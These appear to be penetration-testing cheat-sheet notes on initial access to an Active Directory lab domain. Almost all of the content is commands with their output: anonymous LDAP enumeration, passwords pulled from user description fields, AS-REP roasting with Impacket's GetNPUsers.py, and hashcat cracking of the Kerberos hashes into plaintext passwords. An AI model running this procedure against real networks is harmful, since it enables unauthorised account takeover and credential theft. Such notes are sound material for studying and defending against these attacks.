# Initial Access
## Anonymous LDAP query
### Getting naming contexts
```bash
ldapsearch -h 10.10.10.100 -x -s base namingcontexts
```
```bash
# extended LDIF
#
# LDAPv3
# base <> (default) with scope baseObject
# filter: (objectclass=*)
# requesting: namingcontexts 
#
#
dn:
namingcontexts: DC=change,DC=me
namingcontexts: CN=Configuration,DC=change,DC=me
namingcontexts: CN=Schema,CN=Configuration,DC=change,DC=me

namingcontexts: DC=DomainDnsZones,DC=change,DC=me
namingcontexts: DC=ForestDnsZones,DC=change,DC=me

# search result
search: 2
result: 0 Success

# numResponses: 2
# numEntries: 1

```
## Password in AD User comment
```bash
ldapsearch -h 10.10.10.100 -x -b "DC=change,DC=me" | grep -i description
```
Output:
``` bash
...
description: New user generated password: =W{Z5FM
description: Company default password(Reset ASAP)
...
```
```bash
ldapsearch -h 10.10.10.100 -x -b "DC=change,DC=me" | grep -i "description: New" -A 23
```
Output:
```
description: New user generated password: i+7UKY;
...
sAMAccountName: jessika.luella
```
## AS-REP Roasting
Get accounts with the attribute DONT_REQ_PREAUTH
```
GetNPUsers.py -request -dc-ip 10.10.10.100 change.me/
```
Output:
```
python3 GetNPUsers.py -request -dc-ip 10.10.10.100 change.me/
Impacket v0.9.23.dev1+20210315.121412.a16198c3 - Copyright 2020 SecureAuth Corporation

Name          MemberOf                                       PasswordLastSet             LastLogon                   UAC      
------------  ---------------------------------------------  --------------------------  --------------------------  --------
doreen.elana  CN=Senior management,CN=Users,DC=change,DC=me  2021-09-03 21:00:43.942822  2021-09-05 15:19:18.781665  0x400200 
debbie.alfie  CN=Accounting,CN=Users,DC=change,DC=me         2021-09-03 21:00:43.991219  2021-09-05 15:18:52.978908  0x400200 



$krb5asrep$23$doreen.elana@CHANGE.ME:ca0087b7b39a3351c9583e5828bcf660$9af3abd666a9e17d97a49ebf807584ffcf75af607e2b2c4bf62f7be308206831ba2e8e6e34ce14f88f7986438223d29e2420ddbd41a751a35da5d0c41ceeb28ee6f02d03bc21832ac5b500dbe7cb3d80dd4ebaefcf223c0b4dc8ea8a16e36a6dbeb71eb9fe7229c19b8b0f94626ab88431862845c481ed81c10a8315eb762156136b37309c17bd32c50105f9ed5c84bb7f2d6e21e0b82a79128d685080eb0eeeda8a160222db98bd78051899416f917d03ebf415800d08f26d89bf185868f63f526d1ffb7e1e4e3e42f5e0adfebfc1a0ff3a6b3a19d75fa31ec6ba09eef139cacfcc0299aaea
$krb5asrep$23$debbie.alfie@CHANGE.ME:69437ad0022d1fceba798239434420f3$4d8c41a002e383c5d38b136bbf46330e4a8132263f733094086982721826501ba8f68894fd0faff315ff2430d01afad02c7d71b926fe4303a67a2d92ea07044b63c964606d0f930e94c2747b06ae61fbb49bfa0b87b1b06cf7e172c81da99676590c9415d88ac946b6b3c9d361f493509e1816970ec460a3d40b5e4f6ff9bb4e3c5884b7057491ffb93fb2a96fdc116b353860924c66da1d5a52de40e3cfe76d13e9f436122c869e4fbbb364f1518b48bd75ee0a5611ab3cfd0ac3d60c5c82cdf9eff62fc2ed056e9f827a7aa9219762cf4e910269387374084c7e52c639c40ba042da2c33c8
```

```
python3 GetNPUsers.py -request -dc-ip 10.10.10.100 change.me/doreen.elana
```
Output:
```
python3 GetNPUsers.py -request -dc-ip 10.10.10.100 change.me/doreen.elana
Impacket v0.9.23.dev1+20210315.121412.a16198c3 - Copyright 2020 SecureAuth Corporation

Password:
[*] Cannot authenticate doreen.elana, getting its TGT
$krb5asrep$23$doreen.elana@CHANGE.ME:9fb4b16c4249adbe79033321da923d1f$7d716780c0ca219103000e9a4595c80435bfa9dcde4906625ae0a2f49ca75b8127a1223a79bd0bc2faad9722e4c4dcfe2f021dffb62c4568fcd0edfd2a9f55e9f77d090b1796686d01e9413467af060f11d8ac5193ab52759b8d3456fafc0320257b230650d0b1bd240b39a2533648522d76d8e6ae9456aa8515cfa48c6856882c17aee0f2d3058e48c8d75256af59f76659474417c4c6038cc15a9e7e17a3e0f1a60d66cd8ed3d867132d6718d7701d956b85bc8a312133429c23bc96535779acac8235e795cb8c200c97629ce7501e25639475f5360ea78336913f882f33fc56dfb2639313
```

### Hashcat cracking
> For Rubeus, add `$23` to hash
```
hashcat.exe -m 18200 -a 0 D:\hashes.txt D:\Wordlist\rockyou.txt
```
```
$krb5asrep$23$magdalena.minta@CHANGE.ME:d5677d287475befb8b54e14007b0b71b$37e444c0f5f20201eaf6f958441ce9fed4e98a62b05a18d125375bdcddb65a1cbe96577313435a2e4bbe8047cdba7dee7e01a6ea0ff2c6decf4662e55e558578d59292b779624694234703c365512e67fe7e409789459cad0c74a6a55dd6d65b164ce3e38473be7f30e634e7abe1d6f362ed697087cc66bad829aa6d79040c2d0225f32c405c38e6e92f482f62186347adca85e387bbc52048191658f361f6157616d0a5f54a698b09a0ac944ff80ae5be0843623b8e2db2c580f6f5255f261cab8fa1a6bd73e320db6e367dede59fa88a575673bfa60d24c8b84cf1ea8951a15ef1faf908e6:summer
$krb5asrep$23$eryn.adriana@CHANGE.ME:da1c6faa04cec988eb16fb83cb5572d5$f5a8264130e4effd39e9d7d5d67ef51709b604158e7e2a9170e4fd7023cd2101ff164f3f22c30c9e0a924002306a8ffd35334b7a3d06f61ca4df61209e18fdc5a6ad8a3ff98da4bab23fad45b41b85e36cb1880931bd4905296ad9bcdb9a88ab970fcc6461a699a4f4889ff3337e7a99c160de79b00b7740736b97369c80a745247933cb50f7c8d5759dd924513cd6b55e42d568fabbffdf238141bd15c3036db4cdacc3d3f23bdd4ce5287fde8c49665bb66b03bbaffdb40c13688c476ee024c38d02047f3ff682aef2cfcff623d05e2fcd7509196745668aefe656b797df7e3f5bfcac654e:freddy
```

```
hashcat.exe -m 18200  -a 0 -w 4 hashes.txt rockyou.txt
```
```
$krb5asrep$23$doreen.elana@CHANGE.ME:9fb4b16c4249adbe79033321da923d1f$7d716780c0ca219103000e9a4595c80435bfa9dcde4906625ae0a2f49ca75b8127a1223a79bd0bc2faad9722e4c4dcfe2f021dffb62c4568fcd0edfd2a9f55e9f77d090b1796686d01e9413467af060f11d8ac5193ab52759b8d3456fafc0320257b230650d0b1bd240b39a2533648522d76d8e6ae9456aa8515cfa48c6856882c17aee0f2d3058e48c8d75256af59f76659474417c4c6038cc15a9e7e17a3e0f1a60d66cd8ed3d867132d6718d7701d956b85bc8a312133429c23bc96535779acac8235e795cb8c200c97629ce7501e25639475f5360ea78336913f882f33fc56dfb2639313
:1992
```
```
doreen.elana:1992
```